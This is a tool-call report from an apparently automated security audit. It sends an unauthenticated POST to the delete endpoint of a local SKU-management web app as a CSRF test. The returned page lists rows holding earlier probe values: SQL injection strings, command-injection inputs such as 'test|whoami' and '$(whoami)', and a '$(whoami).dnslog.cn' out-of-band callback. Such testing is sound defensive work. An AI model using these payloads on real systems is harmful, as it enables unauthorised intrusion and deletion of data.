# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: audit_sku_delete_csrf_test
- **Call ID**: 3EeU4cioD8YYRc13rbDYsVnOUk8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: id=12
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_delete.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_delete.php)
[info] redirect #1 [302] -> sku_system.php
[info] request packet (225 bytes):
GET /sku_system.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:8081/sku_delete.php


[info] remote 127.0.0.1:8081 is open
[info] dns: 105ns, connect: 241.591µs, server: 16.78496ms, total: 17.824414ms
[info] response: HTTP/1.1 200 OK (body size: 7790)
[info] request packet [size:225] saved to /home/djx/yakit-projects/temp/http-request-4278821110.txt
[info] response packet [size:7989] saved to /home/djx/yakit-projects/temp/http-response-2284995195.txt
[info] 1 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-2592247669.txt
[info] response packet (7989 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 01:58:58 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7790

<!DOCTYPE html>
<html>
<head>
    <title>SKU System</title>
</head>
<body>
    <h1>SKU System</h1>
    <table border="1">
        <thead>
            <tr>
                <th>ID</th>
                <th>SKU</th>
                <th>Name</th>
                <th>Description</th>
                <th>Details</th>
                <th>Actions</th>
            </tr>
        </thead>
        <tbody>
                            <tr>
                    <td>1</td>
                    <td>&#039;</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=1">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="1">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>2</td>
                    <td>1&#039; OR &#039;1&#039;=&#039;1</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=2">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="2">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>3</td>
                    <td>1&#039; AND &#039;1&#039;=&#039;2</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=3">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="3">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>4</td>
                    <td>1&#039; AND SLEEP(5)-- -</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=4">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="4">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>5</td>
                    <td>test%3Bid</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=5">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="5">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>6</td>
                    <td>test|whoami</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=6">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="6">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>7</td>
                    <td>test%24(whoami)</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=7">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="7">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>8</td>
                    <td>test</td>
                    <td>test%3Bid</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=8">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="8">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>9</td>
                    <td>test</td>
                    <td>test|whoami</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=9">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="9">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>10</td>
                    <td>test</td>
                    <td>test</td>
                    <td>test%24(whoami)</td>
                    <td><a href="sku_product_detail.php?id=10">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="10">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>11</td>
                    <td>test</td>
                    <td>test</td>
                    <td>$(whoami).dnslog.cn</td>
                    <td><a href="sku_product_detail.php?id=11">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="11">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                    </tbody>
    </table>
    <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
